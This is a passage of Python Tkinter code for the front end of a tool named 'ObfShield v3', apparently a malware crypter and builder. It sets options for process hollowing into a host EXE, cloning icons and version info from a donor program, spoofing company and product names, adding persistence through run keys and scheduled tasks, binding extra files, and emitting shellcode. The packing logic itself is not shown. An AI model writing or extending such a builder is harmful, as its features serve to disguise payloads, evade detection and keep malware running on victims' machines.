    # ---- Tab 4: Identity / Host ----
    t4 = ttk.Frame(nb); nb.add(t4, text='Identity / Host')
    f = section(t4, 'Hollowing host')
    add_entry(f, 'Host EXE', var_host := tk.StringVar(value=opts['host']))
    f = section(t4, 'Icon + version info clone')
    add_entry(f, 'Donor EXE', var_donor := tk.StringVar(value=opts['donor_exe']))
    r = ttk.Frame(f); r.pack(fill='x', pady=3)
    ttk.Button(r, text='Browse donor...', command=lambda: var_donor.set(filedialog.askopenfilename(
        filetypes=[('EXE', '*.exe'), ('All', '*.*')]) or var_donor.get())).pack(side='left')
    add_entry(f, 'Company', var_company := tk.StringVar(value=opts['custom_company']))
    add_entry(f, 'Product', var_product := tk.StringVar(value=opts['custom_product']))
    add_entry(f, 'Description', var_desc := tk.StringVar(value=opts['custom_desc']))

    # ---- Log ----
    log = tk.Text(root, height=8, bg='#111', fg='#0f0', font=('Consolas', 9))
    log.pack(fill='x', padx=10, pady=(0, 6))
    def logline(s):
        log.insert('end', s + '\n'); log.see('end')
    def sync():
        v = toggles['persistence'].get()
        state = 'normal' if v else 'disabled'
        for cb in pmrow.winfo_children(): cb.configure(state=state)

    def collect():
        f = {k: v.get() for k, v in toggles.items()}
        o = dict(opts)
        o['mode'] = var_mode.get()
        o['host'] = var_host.get()
        o['drop_path'] = var_drop.get()
        o['run_value'] = var_run.get()
        o['task_name'] = var_task.get()
        o['persist_methods'] = [m for m, v in var_pm.items() if v.get()]
        o['bind_files'] = [x.strip() for x in var_bind_files.get().split(',') if x.strip()]
        o['bind_exec'] = var_bind_exec.get()
        o['donor_exe'] = var_donor.get()
        o['custom_company'] = var_company.get()
        o['custom_product'] = var_product.get()
        o['custom_desc'] = var_desc.get()
        return f, o

    def do_build():
        inp = var_in.get().strip()
        if not inp or not Path(inp).exists():
            messagebox.showerror('ObfShield', 'Choose an input EXE/DLL first.')
            return
        f, o = collect()
        out = var_out.get().strip() or str(Path(inp).with_suffix(
            {'inprocess': '.protected.exe', 'hollowing': '.hollow.exe',
             'dll': '.protected.dll', 'shellcode': '.bin'}[o['mode']]))
        var_out.set(out)
        bbuild.configure(state='disabled'); var_status.set('building...')
        try:
            info = protect_exe(inp, out, f, o)
            logline(f"[+] done -> {out}  ({info['input_size']} -> {info['output_size']} bytes, {info['arch']}, {info['mode']})")
            logline('    flags: ' + ','.join(k for k, v in f.items() if v))
            var_status.set('done')
        except Exception as e:
            logline('[-] error: ' + str(e))
            var_status.set('failed')
            messagebox.showerror('Build failed', str(e))
        finally:
            bbuild.configure(state='normal')

    def do_save_profile():
        p = filedialog.asksaveasfilename(defaultextension='.json')
        if p:
            f, o = collect(); save_profile(p, f, o); logline('[+] profile saved: ' + p)

    def do_load_profile():
        p = filedialog.askopenfilename(filetypes=[('Profile', '*.json')])
        if not p: return
        try:
            f, o = load_profile(p)
            for k, v in toggles.items(): v.set(f.get(k, False))
            var_mode.set(o['mode']); var_host.set(o['host']); var_drop.set(o['drop_path'])
            var_run.set(o['run_value']); var_task.set(o['task_name'])
            var_donor.set(o['donor_exe']); var_company.set(o['custom_company'])
            var_product.set(o['custom_product']); var_desc.set(o['custom_desc'])
            var_bind_files.set(', '.join(o.get('bind_files', [])))
            for m, v in var_pm.items(): v.set(m in o['persist_methods'])
            sync(); logline('[+] profile loaded: ' + p)
        except Exception as e:
            messagebox.showerror('Profile', str(e))

    bar = ttk.Frame(root); bar.pack(fill='x', padx=10, pady=(0, 6))
    bbuild = ttk.Button(bar, text='BUILD PROTECTED EXE', command=do_build)
    bbuild.pack(side='left', padx=4)
    ttk.Label(bar, textvariable=var_status).pack(side='left', padx=10)
    ttk.Label(bar, text='ObfShield v3  |  mingw-w64  |  x86 / x64', foreground='#666').pack(side='right')
    sync()
    root.mainloop()

if __name__ == '__main__':
    sys.exit(main())
